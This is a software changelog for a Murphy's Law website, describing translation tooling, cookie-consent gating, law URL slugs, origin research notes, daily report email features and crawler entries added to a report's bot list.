- XLIFF tooling for the translation batch of issue #451 (phase 2): `npm run i18n:export` writes one XLIFF 1.2 file per language (`zh`, `es`, `id`, `pt`, `fr`, `ja`, `ru`, `de`) with every page of `shared/content` split into heading, paragraph, list item, quote and table cell units, plus each page's title and meta description and the chrome strings when `shared/content-i18n/chrome.en.json` exists; markdown links, bold, italics, code, inline HTML, URLs and `{{ARCHIVE_SIZE}}` become inline tags, and the English `source_hash` and `source_version` are written at export. `i18n:prefill` drafts the empty targets with the Anthropic API (`claude-sonnet-5-5`, the glossary in the prompt, `needs-review-translation`, resumable, `--dry-run`), `i18n:import` validates the returned files and writes `shared/content-i18n/<code>/<source_file>` with the hash and version from the XLIFF (refusing hostile or damaged returns: added markdown or HTML, changed sources, missing or extra units, unfinished states, added markup is refused even when it sits inside protected tag text; pages whose English changed are not written without `--allow-stale`; bare web addresses are refused; a chrome file must match `chrome.en.json`; files are written atomically; prefill stops on a rejected request; stale English pages fail the run unless `--allow-stale`), and `i18n:glossary-export` writes the glossary as CSV for the service. `shared/content-i18n/glossary.yml` and `README.md` hold the glossary and the workflow. A returned skeleton that differs from the exported one (a translation tool turned a URL in a code block into a link) no longer refuses the page: while the English page is unchanged the import uses the skeleton rebuilt from it and prints a warning. Nothing generated is committed and no page is translated yet. The README states that a locale may go live only when `reviewed_by` is set and no unit is left at `needs-review-translation`. A backslash placed right before a protected tag (which would escape the restored link or code syntax) is refused. Bump: root 2.6.351. Root tooling only: `scripts/i18n/` (covered at 100% by `npm run test:i18n:coverage`, which `npm run test:scripts` runs), new dev dependencies `saxes` and `js-yaml`.
- Consent before tracking: no Google Analytics, Pendo, Sentry or Google AdSense loads, and none of their cookies or storage is created, until the visitor has chosen, for every visitor and not only those in the EEA and UK. A bar fixed to the bottom of the page (it overlays the bottom edge but does not reflow the page, lock scrolling or trap focus) offers "Accept all", "Reject all" and "Manage choices" as three buttons of the same style; "Manage choices" and a new "Privacy choices" link in the footer (also linked on the privacy page) open a dialog with one checkbox per group: "Analytics and diagnostics" (Google Analytics, Pendo and Sentry; Sentry is gated because it sends the visitor's IP address, page address, errors and timings on every visit) and "Advertising" (Google AdSense). With no choice, nothing loads; a rejected group stays off and the site works the same. The choice is kept in local storage as `murphys_consent` (not a cookie, so the site still sets no cookies of its own), is asked again after a year, and can be changed or withdrawn at any time; withdrawing a group that already loaded deletes the cookies and storage this site can reach (`_ga*`, `__gads`, `__gpi`, `__eoi`, `FCCDCF`, `FCNEC`, `_pendo_*` and the random visitor ID; cookies Google sets on its own domains cannot be reached from the page) and, when the service had already loaded on that page, reloads it so the service stops; another open tab follows a withdrawal the same way (a group it allows is started there, and a withdrawal reloads that tab only once it is in the background, so nothing the visitor is typing is lost). Turning off a group that is already running asks for a second click first and says the page reloads and anything typed and not sent is lost. If the choice cannot be written to storage, the stale stored choice is removed, so a reload cannot read an old allowance back. The Pendo install snippet and the Google Analytics stub moved out of `web/index.html` into the loaders (`consent-gating.test.ts` pins that the page template names no tracker), so an event raised before consent has nowhere to queue and is never sent later; the `dns-prefetch` hints to Google moved out with them. `hasConsent` in `src/utils/consent.ts` is the source of truth and `canLoad(category)` in `third-party.ts` adds the host check; `Sentry.init` (moved with its unchanged options into `src/utils/telemetry.ts`) runs only inside a function that checks it; the AdSense script is added when advertising is allowed even after the page's content-ready event has fired, and the footer ad is armed the same way a page that loaded with consent arms it, so the ad behaves as before (one footer ad, no new ad on later in-app navigation). A latent ordering bug is fixed on the way: `window.adsbygoogle` alone (the queue the footer creates) no longer counts as "the script is loaded". The bar and dialog exist only where the services can load (the production site, not Kindle) and use design tokens only; the privacy page (version 1.3.0) describes the choice, where it is stored and how to change it, and each service says it loads only if allowed. Not done here: a self-built bar is not a Google-certified consent platform (TCF), so for visitors in the EEA, UK and Switzerland Google serves only non-personalized or limited ads, whatever they accept; see TODO.md. Bumps: root 2.6.346, web 3.4.186, backend 2.3.138, iOS 1.2.17 (build 33), Android 1.2.17 (code 24).
- Structured data and internal links for `/examples`, the best-performing page in Search Console (4,138 impressions, 91 clicks and position 4.8 in 28 days). The page now carries one schema.org `CollectionPage` block (with `isPartOf` the `WebSite` and a `mainEntity` `ItemList` of its four topic pages `/examples/tech`, `/examples/work`, `/examples/travel` and `/examples/everyday-life`, all canonical absolute URLs) next to its existing `BreadcrumbList`. The prerender and the app build it with one function (`buildExamplesPageJsonLd`) under one script id (`jsonld-examples-page`), so the app replaces the prerendered block instead of duplicating it. It replaces the app's old `Article` block, which named an author and gave a `dateModified` of "now" that the page does not show. The hub's intro now links its four topic pages, which it did not link before, so every page the list names is linked on the page. The prerender's JSON-LD serialiser writes `<` as `\u003c`, so no value can close the script element or open a comment. Contextual links to `/examples`: a sentence in the body copy of `/origin-story` (ending its "Evolution and Cultural Impact" opening paragraph) and of `/murphys-law-vs-sods-law` (both only listed it in a link list before) and a "Real-life Murphy's Law examples" button in the home page's "Browse by Theme" section, in the prerender and the app. Tests pin the JSON-LD (types, URLs against the real routes, no author or dates, serialiser safety) and each link. The topic pages keep their prerendered `Article` and `BreadcrumbList` unchanged. `shared/content` ships in the apps, so the versions are bumped: web 3.4.179, root 2.6.339, iOS 1.2.15 (build 31), Android 1.2.15 (code 22).
- Slugs are accepted wherever a law id is, and no existing URL changes (step 2 of moving law pages from `/law/<id>` to `/law/<slug>`; step 3, serving slug pages as the canonical URL with redirects, waits for the Search Console baseline in issue 462). `GET /api/v1/laws/{id}`, `GET /api/v1/laws/{id}/related`, `GET /api/v1/og/law/{id}.png`, the law page `/law/<id-or-slug>`, the embed `/embed/law/<id-or-slug>` and the oEmbed endpoint take either a numeric id (which keeps working forever, `0123` included) or a slug, through one rule, `parseLawRef` in `backend/src/utils/law-slug.ts`: all digits is an id; anything else of the shape of a slug (lowercase letters and digits in words joined by single hyphens, at most 80 characters) is a slug, read case-insensitively, so `/law/Greys-Law` finds `greys-law`; a slug is never all digits (`slugify` prefixes `law-`), so the two never collide. A reference that is neither (`0`, `1.5`, `a_b`, `trailing-`) is a `400` on the API and a `404` page elsewhere; an unknown slug and a law that is not published are a `404`, never a 500; the fixed routes `random`, `duplicates` and `suggestions` still win and cannot be slugs. Voting stays by id. `law_id` in the related-laws answer is always the numeric id, and the related ordering uses it. A `/law/<slug>` page is the same page as `/law/<id>` and names the law by its id everywhere: the canonical URL, `og:url`, hreflang, structured data and every share, vote and favorite link keep `/law/<id>`, so no second canonical URL appears (the app's layout keeps the canonical the server wrote instead of copying the slug address into it; a test pins that after the law loads the canonical is the id URL). Nothing links to a slug yet: the sitemap, prerender, feeds, emails, push, the apps and the SDK/CLI/MCP output still use ids. nginx: `/law/<slug>` and `/embed/law/<slug>` reach the prerendered page or, for a law the static build lacks, the backend (`location ~ ^/law/(\d+|slug)$`, with the image route `/api/v1/og/law/<id-or-slug>.png`; only the slug part is case-insensitive, so `/LAW/...` and `/EMBED/...` still get the static 404), so a probe such as `/law/login` that used to get the static 404 now costs one indexed lookup and still gets a 404; `nginx.conf` is installed by the deploy workflow, so the slug pages go live with the next deploy. OpenAPI: the `id` parameter is `oneOf` an integer or a slug pattern. SDK `getLaw(idOrSlug)` (documented), CLI `murphy get <id|slug>`, MCP `get_law` takes `law_id` or `slug` (exactly one). Known, unchanged: `/law/0123` still serves law 123 at a second URL. Bumps: root 2.6.348, web 3.4.188, backend 2.3.140, SDK 0.2.7, CLI 0.2.1, MCP 1.3.1.
- Every published law now has a permanent, unique URL slug, and the API returns it. This is step 1 of moving law pages from `/law/<id>` to `/law/<slug>`: no URL, router, sitemap, canonical, redirect, email, feed or mobile change, and `GET /api/v1/laws/<slug>` is still a 400 (the API, SDK, CLI, MCP server and nginx accept slugs in step 2). `slug` is added to every row of `GET /api/v1/laws` and to `GET /api/v1/laws/{id}` (OpenAPI `Law` schema and the SDK `Law` type). Until now only the roughly 100 hand-added laws had one and all the others were NULL. One rule, `slugify` in `backend/src/utils/law-slug.ts`, is shared by the backfill, the publish paths and the add-laws generator: lowercase, apostrophes dropped (so `Gall's law` stays `galls-law`, as migration 007 and the 25 reviewed laws of migration 016 already have), accents folded to ASCII, every other run of characters becomes `-`, cut at a word boundary to 60 characters without ending on a word such as "the", a purely numeric result gets a `law-` prefix so a slug can never be mistaken for an id, and a word that is or may become a route (`random`, `duplicates`, `suggestions`, `related`, `vote`, `search`, ...) is never a slug on its own. A law with a title is named from it; a law with no title or a generic one (`Corollary`, `Comment`, `Corollary 2`: 218 of the 2,505 laws on the live site, and 1,858 have no title at all) is named from the opening words of its text, which reads better and is better for search than `law-123`; `law-<id>` is only the last resort when a text has no letter or digit. A collision gets `-2`, `-3` in id order (laws with a real title are named before the rest, so a title is not pushed to `-2` by someone else's opening words). Ids differ between databases, so the suffix of a new collision can differ between a local archive build and production, which is fine because each database assigns its slugs once and they are then fixed. Run over the live site's 2,505 laws the rule gives 2,505 distinct slugs, 17 of them with a suffix. The slugs are written by code, not SQL, because SQLite cannot fold accents or collapse punctuation like the application does: `assignPublishedLawSlugs` runs after the SQL migrations in `npm run migrate` (so production assigns its own at the next deploy, and a run that has nothing to do changes nothing), at the end of `npm run build:db` (the archive laws come in after the migrations), and in the same transaction as every admin action that publishes a law (approve, restore, split, and the corollaries that follow their parent); a law published by hand with the local `review-laws` tool gets its slug at the next migrate. It only fills a NULL slug, so an existing slug is never rewritten. A submission waits without a slug until it is published, so a rejected one does not use up a name and the text can still change. Migration `028_law_slug_immutable.sql` adds a trigger that refuses to change or clear a slug that is set (a rename must be a deliberate future migration) and an index on the published laws without one. It follows the law-enrichment migration 027. `generate-add-laws-migration.ts` now uses the same `slugify`. New tests cover accents, apostrophes, collisions, generic and empty titles, idempotence, every publish path, the trigger, the migrate step and a guard over a migrated archive (every published law has a unique, well-formed slug and the existing slugs are unchanged). Backend bumped to `2.3.135`; SDK to `0.2.5`; root to `2.6.336`.
- Origin research for four more laws, written by an assistant from sources it read on 2026-12-01 and not checked by a person (the two inserted notes carry 2026-12-01 as their written date, which the law page prints as "Reviewed" until a written-by-assistant label replaces it in a separate change): Poe's law (documented), Occam's razor (disputed: the usual wording is not Ockham's, and the sources we cite give 1852 for the term and 1649 for a Latin coinage claim), Reilly's law of retail gravitation (documented) and the inverse law of ninja (unknown: TV Tropes documents the trope and names no originator). Migration 029 sets only the origin columns on Poe's law and Occam's razor, which already had an editorial note, so their explanation, example, source and reviewed date (2026-07-21, when a person reviewed them) are unchanged, and inserts a note for the other two (a law that already has one is skipped). Each law is found by its exact text, and only when exactly one published law has it, so after a deploy check that each has an `origin_status`. 029 depends only on the columns from 027, and the migration runner applies every migration not yet recorded in filename order, so it does not matter whether another migration numbered 028 is deployed before or after it. Grey's law and Hanlon's razor are unchanged. Backend bumped to `2.3.136`; root to `2.6.337`.
- Origin research on a law page, with Grey's law and Hanlon's razor as the first two laws to have it. A law with origin research now shows an "Origin and history" section (a status badge, "Origin documented", "Origin disputed" or "Origin unknown", then a summary, the earliest source we found, a caveat, and always a link to send us a source) and a numbered "Sources" section that says what each source backs up, after its editorial note. A law with an origin section no longer shows its "Source status" line or card, because the badge says it; every other law keeps the page it has today. Migration 027 adds five optional columns to `law_annotations` (`origin_status`, `origin_summary`, `origin_caveat`, `earliest_known`, and `sources` as a JSON array of label, https address and what it supports). It fills in the two laws, found by their exact text and only when exactly one published law has it, because ids differ between environments and titles can too; a database without the law, or with two, gets no row and nothing reports it, so after the deploy check that both laws have an `origin_status`. Hanlon's razor is credited to Robert J. Hanlon in Arthur Bloch's 1980 *Murphy's Law Book Two*, with a similar 1941 remark by Heinlein; no source names who first wrote Grey's law, and the page says so (its caveat ends at "we do not guess", because the section always adds the "Send us a source" link after it). `reviewed_at` for both is the date the text was written, not a date a person verified it. `GET /api/v1/laws/{id}` returns the new fields inside `editorial` (a blank field is left out), and the law list marks a law that has an editorial note with `has_editorial: true` (never `false`), so the build fetches it in full without anyone adding its title to the reviewed list; the laws already on that list stay on it. The app and the prerender build the sections with one function (`web/src/utils/law-enrichment.ts`, with a DOM-free escape because the static build runs in Node, and no `Object.hasOwn`, which older browsers lack), the badge uses the success, orange and warning tokens with dark counterparts, and `web/DESIGN.md` documents it. The sanitized database copy's column list includes the new columns. Web bumped to `3.4.175`; backend to `2.3.134`; SDK to `0.2.4` (new optional types); root to `2.6.335`.
- Charts in the daily report's HTML email. The 30-day trend of 19 figures now sits under the number it describes: free disk; frontend, API and database response times and memory; total requests and bandwidth; failed SSH attempts and currently banned and total bans; backup size and total backup size; attack attempts, total requests, 4xx and 5xx errors; the nginx section's total requests; plus a stacked chart of the status classes and the five busiest addresses on one scale. They are table cells (no images, so nothing to block), with today in dark ink, days past a threshold in amber (memory above 85%, free disk below 3 GB), a pale slot for a missing day and a sentence under each chart with the minimum, maximum, today and the trend, which also carries the data in Outlook. The plain-text email is unchanged and a test pins that. The figures come from a history file that each run adds today to (`/var/log/performance-metrics/daily-report-history.json`, or `REPORT_HISTORY_FILE`); the first run fills earlier days from what the server still holds (the hourly performance CSV for free disk, response times and memory; the backup file names; the 14 rotated nginx logs for requests, bandwidth, errors, status codes and addresses), counting each nginx-log day only up to the time of the report so the days compare (the performance figures are whole-day averages, and today's is the mean of the last 24 hourly rows). Failed SSH attempts, bans, total backup size and attack attempts have no source for earlier days and fill in from now on, so the first report shows short charts. Gmail clips a message near 102KB, so the renderer drops charts (top addresses, status classes, then bar charts from the bottom up) to stay under 98,000 bytes and says how many it left out; the layout is in the design spec (`docs/superpowers/specs/2026-10-11-daily-report-email-design.md`, pattern L). A chart or the history file that fails is logged and left out, never stopping the report. Backend bumped to `2.3.132`; root to `2.6.333`.
- A "SIGNUP PROTECTION" section in the daily report, so the effect of the signup bot checks shows without reading server logs. It reports the last complete UTC day (the report goes out at 5 AM UTC, when today holds only five hours): the POSTs to `/api/v1/subscriptions` by nginx status (attempts, refused with a 400 (a missing or bad form token, an invalid address or an unreadable body), rate limited, failed), the 202 answers that sent no email (a filled trap field, the per-address limit, a suppressed or already subscribed address), the confirmation emails sent and confirmations received that day, and the unconfirmed and suppressed address totals from the database. It warns when 10 or more confirmation emails went out and fewer than one in five was confirmed, and then suggests adding Turnstile. The request counts come from the nginx access log and its first rotation (nginx rotates at midnight UTC, so by the 5 AM report all of yesterday is in `access.log.1`; the day is matched in the timestamp field and the URL may carry a trailing slash or a query), and the email counts from a new `confirmation_sends` record (migration 026: one row per confirmation attempt with its time and outcome and no address, written by the signup and pruned after 90 days), so a resend or a failed send cannot distort them. It starts empty, so the first report after the deploy shows zero emails sent. The counts do not come from the API's own output: PM2's `out_file` (`logs/api-out.log`) is not where the files are on the server (they are numbered and empty), so the `[subscribe]` log lines would not be reliable to count. The request line is matched as the access log's first quoted field, so a User-Agent that mentions the URL is not counted. Each source reports itself as unavailable (and logs why) without stopping the report. Backend bumped to `2.3.124`; root to `2.6.315`.
- A `triage-user-agents` skill (`.claude/skills/triage-user-agents/SKILL.md`) for the daily report's "Suspicious User Agents" list, run end to
  end: one verdict per user agent (hide a self-identifying crawler, keep a scanner or an unknown listed), the `KNOWN_BOT_REGEX` and test change as
  one commit, `/pr-review-toolkit:review-pr` before the pull request, one Codex review request, every finding fixed, every thread answered and
  resolved, and a rebase merge once the 10 required checks are green (`--admin` only when the user says so; otherwise the PR stops green and waiting). Documentation only: no version bump.

### Changed
- The law page cue on Browse result cards and category page cards names what the law page adds, since the card already shows the whole law. A law the list flags with `has_editorial` reads "Read the editorial note and its source", a corollary keeps "See the law this corollary belongs to", and every other law reads "See this law's context and source status" (the "In context" and "Source status" sections). It read "Read the full law", which promised text the card already shows. `has_editorial` is added to the web `Law` type; the API already returned it. Opens from the cue are still reported with `open_method: 'law_page_cue'`. Trending Now cards use the same cue, so their link no longer reads "Read the full law". Bump: root 2.9.110, web 3.7.84.
- `/murphy/poster.html`, the old Art.com affiliate poster store (the program ended in 2018), now answers a 301 to `/posters`, the free printable posters, instead of the `/murphy/` 410. The redirect is in the legacy table in `nginx.conf`; `web/tests/nginx-scanner-defense.test.ts` pins the URL, checks that its target is a prerendered route and that no scanner rule or 410 answers it first. Issue 443's print-on-demand store is not built: `/posters` already serves the site's own free posters, and the store needs a platform, designs and image rights that are still undecided. Bump: root 2.9.90, web 3.7.64.
- Recorded in `TODO.md` what the 2026-12-19 search for the source of `GET /category/null` ruled out (every category link builder, the production and hydrated category pages) and the options left, so the item is not searched again from scratch. Bump: root 2.9.81.
- Imported the translation service's new text for `murphys-law-vs-sods-law` (the two-sentence definition and the closing paragraph that links the origin story and the calculator) and `privacy` (the daily-email, Pendo and Open Library sentences) into all eight languages (zh, es, id, pt, fr, ja, ru, de), and emptied `shared/content-i18n/stale-allowlist.json`, which held those 16 pages as stale since 2026-12-03 and 2026-12-06 (the check fails once an entry is 30 days old). Each page's `source_hash` and `source_version` (privacy 1.4.0, sods-law 1.2.0) now match the English file. `native_reviewed_by` keeps the language's existing native reader, and `native_reviewed_on` and `reviewed_on` are 2026-12-19 (the native readers approved the new files). The mechanical edits the markdown lint needs were repeated: em dashes became ` - `, and the French cookie names are in straight quotes. On the Sod's Law page the Chinese, Russian and Japanese wording follows the glossary and the origin story page (索德定律, закон Сода, 火箭滑车, ロケットそり), and the Russian pages spell Мёрфи with ё. The two German pages are in the formal "Sie" (the re-imported text), so their descriptions are too; the rest of the German site says "du", and the German reader asked for these two pages in "du" too, so they are to be redone (see `TODO.md`). Bump: root 2.9.85.
- The daily report's "Suspicious User Agents" section no longer lists Trendiction's trendictionbot (43 requests on 2026-12-19 from two addresses that fetched `/robots.txt` and pages; its user agent names trendiction.de/bot). `trendictionbot` is added to `KNOWN_BOT_REGEX` in `backend/scripts/log-analyzer.sh`; this only hides it from the report, nothing is blocked. GenericWebCrawler (no owner or URL), WeberBot (placeholder example.org/scan URL, no owner), ModatScanner (a scanner), the `(Gort)` Safari 8 agent and the empty `-` agent (no owner), and the browser-like Chrome agents (no bot name; listed only through the request line) stay listed. Backend bumped to `2.3.167`; root to `2.9.73`.
- The daily status report opens with a "RESTART NEEDED" notice, above the at-a-glance summary, whenever the server marked a reboot as required (`/var/run/reboot-required`). It names the packages that asked for it (`/var/run/reboot-required.pkgs`; blank lines and Windows line endings are ignored) and adds a "Restart needed" line to the summary so the summary is not all green beside the notice. It is absent otherwise. A package list that cannot be read for any reason other than being absent is logged. `REBOOT_REQUIRED_FILE` overrides the marker path in tests only.
- The daily report's Off-site copy row shows a green tick (`[OK]` in the plain-text part) only when the last copy succeeded and its log time is known, recent (under 30 hours) and not dated in the future. A failed, stale, interrupted, not-configured, time-less or future-dated result shows the `!` warning instead, and a backup log that cannot be read now says so with the reason instead of "no result in the backup log". Bump: root 2.9.78, backend 2.3.169.
- The daily report's Law of the Day is set in bold, 16px type. When `sqlite3` fails the section now says it could not read the law of the day (and the failure is logged) instead of reporting "No law of the day set"; the "no law" fallback is not bold.
- The web app samples 10% of Sentry transactions again: `tracesSampleRate` in `web/src/utils/telemetry.ts` goes from `1.0` back to `0.1`, the backend's rate. It was raised so the performance reports of 2026-11-15 and 2026-11-19 had enough real-user samples; both are done. The comment beside the option and the test in `web/tests/telemetry.test.ts` now say 10%; `web/tests/sentry-sampling.test.ts`, which only repeated that test with a source-text regex, is removed. Bump: root 2.9.68, web 3.7.52.
- The `Expires` date of `/.well-known/security.txt` in `nginx.conf` moves from 2027-11-06 to 2027-12-10 (RFC 9116 asks for less than a year ahead), and the renewal item in `TODO.md` carries the new date. The test that fails 30 days before the date passes already reads it from `nginx.conf`; it now also fails if the date is 365 days or more ahead. The date is not renewed automatically: the deploy installs `nginx.conf` as it is, so a deploy-time date would go stale after a year without a deploy, and the deploy script is close to the 21,000-character limit on workflow expressions. Bump: root 2.9.71.
- The `/posters` page is shorter. The intro now reads "Free to download and print posters. Each is a 2:3 PNG or SVG on a white background, made for a 24 x 36 inches poster." (no poster count), the single-law section loses its "One law for each of the 39 categories." line, and a single-law tile no longer shows a "Single law" label or the law's text (the poster already shows it). The "8 laws" label on collection tiles and the "8 laws on each of 34 posters." line are gone too, and the styles they left unused (`.poster-law`, `.poster-kind`, `.poster-section-note`, `.poster-help-note`) are removed. Each tile's two full-width buttons become two lines, "Download the <name> poster" on its own line, with two small [PNG] and [SVG] buttons together on the line below whose names for screen readers add the verb, the poster name and the file size ("PNG, download the Bus laws poster, about 1.3 MB"). "How to print" is reworded (inches throughout, one idea per bullet) and set with relaxed spacing between items and a line length of 68 characters; "Use and credit" is now its own section with the same heading and text style instead of a bold lead-in. Bump: root 2.9.66, web 3.7.50.
- The daily report's "Suspicious User Agents" section no longer lists KyprosaBot (5 requests on 2026-12-16 from one address that fetched `/robots.txt` and `/`; its user agent names crawl.kyprosa.com), SEOJuice's SearchBot (4 requests from two addresses that fetched `/robots.txt`, `/llms.txt` and pages; its user agent names seojuice.io/bot) and BoldwinAdsTxtBot (3 requests from one address that fetched `/app-ads.txt`; its user agent names bold-win.com). `kyprosabot`, `seojuice` and `boldwinadstxtbot` are added to `KNOWN_BOT_REGEX` in `backend/scripts/log-analyzer.sh`; this only hides them from the report, nothing is blocked. The research-scanner (says `scan`), `readylist-scrapper` and `keys-so-bot` (no owner or URL; keys-so-bot rotates over many addresses and fetches `/law/` pages) and the browser-like Chrome agents (real visitors, a `/robots.txt` fetcher and a bug-bounty path prober) stay listed. Backend bumped to `2.3.162`; root to `2.9.59`.
- The daily report's "Suspicious User Agents" section no longer lists MCPHereBot (6 requests on 2026-12-15 from one Azure address that probed `/.well-known/mcp*` and `ai-catalog.json` server-card paths; its user agent carries the crawler's own GitHub repository URL, github.com/MoizAhmedd/mcp-here). `mcpherebot` is added to `KNOWN_BOT_REGEX` in `backend/scripts/log-analyzer.sh`; this only hides it from the report, nothing is blocked. Left listed: `TestUserAgent` and the `(Gort)` Safari 8 agent (no owner or URL), `readylist-scrapper` (names itself and obeys robots.txt, but gives no owner or URL), the malformed `Chrome/86.0.4 240.111` agent (hits the site by IP address) and the browser-like Chrome agents. Backend bumped to `2.3.161`; root to `2.9.58`.
- The daily report's "Suspicious User Agents" section no longer lists Cartographer's search crawler CartographerBot (3 requests on 2026-12-14 from one address that fetched `/robots.txt` and then pages; its user agent names cartographer.so/bot, a page that describes it as a search-engine crawler whose requests are signed). `cartographerbot` is added to `KNOWN_BOT_REGEX` in `backend/scripts/log-analyzer.sh`; this only hides it from the report, nothing is blocked. The RecordedFuture Global Inventory Crawler (no owner page), the research-scanner and Taktikal-Scanner scanners, PA-Leads and TestUserAgent (no owner), and the browser-like Chrome agents (real visitors plus agents that fetch `/robots.txt`) stay listed. Backend bumped to `2.3.160`; root to `2.9.56`.
- The daily report's "Suspicious User Agents" section no longer lists Adnimation's ads.txt verifier AdnimationBot (2 requests on 2026-12-12, from AWS addresses that fetched `/ads.txt`, `/app-ads.txt` and `/robots.txt`; its user agent says "ads.txt and app-ads.txt verification" and names adncdn.net/bot and a support address at adnimation.com). `adnimationbot` is added to `KNOWN_BOT_REGEX` in `backend/scripts/log-analyzer.sh`; this only hides it from the report, nothing is blocked. The Palo Alto Cortex Xpanse, Modat and Censys scanners, Polon and TestUserAgent (no documented owner), `-`, and the browser-like Chrome and QIHU 360EE agents stay listed. Backend bumped to `2.3.156`; root to `2.9.39`.
- The initial JavaScript is 359,358 bytes instead of 481,783 (about 27% under the 480 KB budget, issue 520), and the legacy bundle goes from 567,878 to 403,586. The Markdown pages (about, origin story, privacy, terms, contact, examples and its four sub-pages, why-murphys-law-feels-true, project management, developers, the best, funniest, work, technology, vs-sods-law and Crane's Law pages) and `marked` with the Markdown text of the 19 shared content files are now one chunk, `content-pages` (about 124 KB, 173 KB for the legacy build), loaded the first time one of those routes renders instead of with the entry. `web/src/router.ts` gets `definePreload(name, load)`: a route with a preload waits for it before anything else, so the page on screen (or the prerendered markup of a direct visit) stays until the chunk arrives, its cleanup does not run early, a chunk that arrives after the visitor moved on is dropped, a chunk slower than 300 ms shows a thin loading bar at the top (`route-loading` on `<html>`, no motion for reduced-motion visitors), a failed load during in-app navigation loads the page from the server instead (the address already names it, and a stale chunk after a deploy is replaced; on the first render of a page the error banner is shown and the page kept), and once the loader has finished the routes sharing it render in the same tick as before. The service worker precaches the modern chunk, so these pages still open offline; the legacy chunk is not precached, like every legacy bundle, so a browser on the legacy build fetches it 3 seconds after load and the worker's runtime cache keeps it. A failed chunk load is also reported to Sentry (tag `stage: route-chunk-load`), since the router handles the rejection and nothing else would see it. No page, URL or content changes. The budget in `scripts/check-web-budgets.mjs` stays at 480 KB. Bump: root 2.9.38, web 3.7.30.
- The daily report's "Suspicious User Agents" section no longer lists Jambot (107 requests on 2026-12-10, all from one address that fetched `/robots.txt` and then pages; its user agent names jambot.com/webmaster.html and a crawler contact address at jambot.com). `jambot` is added to `KNOWN_BOT_REGEX` in `backend/scripts/log-analyzer.sh`; this only hides it from the report, nothing is blocked. FlowIQLabsBot (its info URL is `scanning-info` and the agent carries `scan`, so it is always listed), the research-scan and Palo Alto Cortex Xpanse scanners, RobotsTxtFetcher and TestUserAgent (no owner), `-`, the Gort Safari 8 agent and the browser-like Chrome agents stay listed. Backend bumped to `2.3.155`; root to `2.9.32`.
- The daily report's "Suspicious User Agents" section no longer lists Shenma's YisouSpider (10 requests on 2026-12-09, from several Chinese addresses) or CheckMark Network's brand-protection crawler CheckMarkNetwork (9 requests, info URL at checkmarknetwork.com/spider.html). `yisouspider` and `checkmarknetwork` are added to `KNOWN_BOT_REGEX` in `backend/scripts/log-analyzer.sh`; this only hides them from the report, nothing is blocked. HeyFeedBot (no documented owner), dead-link-checker (a private Tencent git URL), VortexBot (placeholder example.com URL), the Taktikal and Palo Alto Cortex Xpanse scanners, TestUserAgent and the browser-like agents stay listed. Backend bumped to `2.3.153`; root to `2.9.30`.
- The daily report's "Suspicious User Agents" section no longer lists SketchEngine's SpiderLing (96 requests on 2026-12-08, from one address, with an info URL at sketchengine.eu/crawler) or Brave Search's Bravebot (5 requests, info URL at search.brave.com). `spiderling` and `bravebot` are added to `KNOWN_BOT_REGEX` in `backend/scripts/log-analyzer.sh`; this only hides them from the report, nothing is blocked. HomepageResearchBot (no owner or URL), the Palo Alto Cortex Xpanse and Modat scanners, Gort, and the browser-like agents stay listed. Also fixes the `prune-stale-assets` command-line test, which began failing after 2026-12-07 because its "recent" files were dated from a fixed 2026-11-12 while the spawned script reads the real clock (test only). Backend bumped to `2.3.152`; root to `2.9.29`.
- The favorite button on a law page now shows a visible "Save" label next to its bookmark icon, in the app's card (`web/src/views/templates/law-detail.html`) and in the prerendered card (`web/scripts/ssg.ts`), so the page does not change when the app takes over. The button only had a tooltip, which does not show on phones, so a visitor could not tell that the icon saves the law. The label reads "Saved" once the law is saved, and the accessible name starts with the visible word ("Save to favorites", "Saved, remove from favorites"), as WCAG 2.5.3 (Label in Name) asks; axe flagged the first version, whose name was still "Add to favorites". The group around the button is named "Favorites" instead of "Add to favorites", which would have contradicted the button's name. Bump: root 2.9.28, web 3.7.23.
- `/murphys-law-vs-sods-law` now ends with one next step instead of a list. Its "Keep exploring" section was a five-link list (original laws, office laws, the origin story, the Sod's Law Calculator and the examples) that repeated the archive buttons under the title and the examples link in the body copy. It is now a short closing paragraph that points to `/origin-story`, with the Sod's Law Calculator as the one supporting link. The same paragraph replaces the list in the eight translations (de, es, fr, id, ja, pt, ru and zh). Those sentences were written without the translation service and wait for a native reader. The translations were already stale and allowlisted (dated 2026-12-03), so their `source_hash` is unchanged and they stay allowlisted until the next re-import. The web test for the article now checks that the origin-story and calculator links are present and in that order, and TODO.md tracks the native reader's check of the new paragraph. Bumps: root 2.9.14, web 3.7.10, iOS and Android 1.2.19 (build 35 / code 26), page metadata 1.2.0.
- On a law page in the app, the Related Laws section now comes right after the law card and its corollaries, ahead of In context, the editorial note, Source status and Keep exploring, so a visitor who finishes a law sees a next law to open without scrolling past the other sections. The section also gets the same bottom spacing as the sections around it. The prerendered page is unchanged. The corollaries e2e spec now measures the banner against Related laws. Bump: root 2.9.13, web 3.7.9.
- The button row under the title of `/murphys-law-vs-sods-law` no longer repeats the original and office laws links that the article text already gives. It now offers Browse all laws and All categories, which the article text does not link, so the row and the end of the article offer different paths. A test checks that no row link appears in the article text, and the article page test now expects Browse as the primary button. Bump: root 2.9.12, web 3.7.8.
- The daily email signup on the home page now sits right after the Law of the Day, instead of at the end of the page after the calculator and Submit Your Own, so a visitor sees the offer while reading the daily law. Bump: root 2.9.10, web 3.7.6.
- The moderation search box also finds a law by its id: a query that is only digits matches `laws.id` besides the title and text (and the corollary text), in every status filter (the id of a corollary shows the card of the law it belongs to, like a match on its text), and the placeholder now reads "Search title, text or law ID". It is for chasing an id from the 404 report (ids 1917, 1920 and 2263 turned out to have no row, 2373 is rejected). Bump: root 2.9.7, backend 2.3.147.
- The daily report's suspicious user agents no longer list FreeSerp's FreeSerpAIBot (names itself and gives freeserp.ai), HaloScan's HaloBot (documented at haloscan.com/en/crawler-haloscan, which halomelette.com redirects to; its older requests had no info URL) or Epochal-Search (documented at crawler.epochal.com). This only hides them from the report; nothing is blocked. Left listed on purpose: `visionheight.com/scan` and Palo Alto Cortex Xpanse (scanners), `360Spider` (a browser string with a stray `User-Agent:` prefix from addresses with no reverse DNS, so nothing confirms it is Qihoo's crawler), and the browser-looking Chrome and Firefox agents and QIHU 360EE (the 360 browser). Backend bumped to `2.3.150`; root to `2.9.22`.
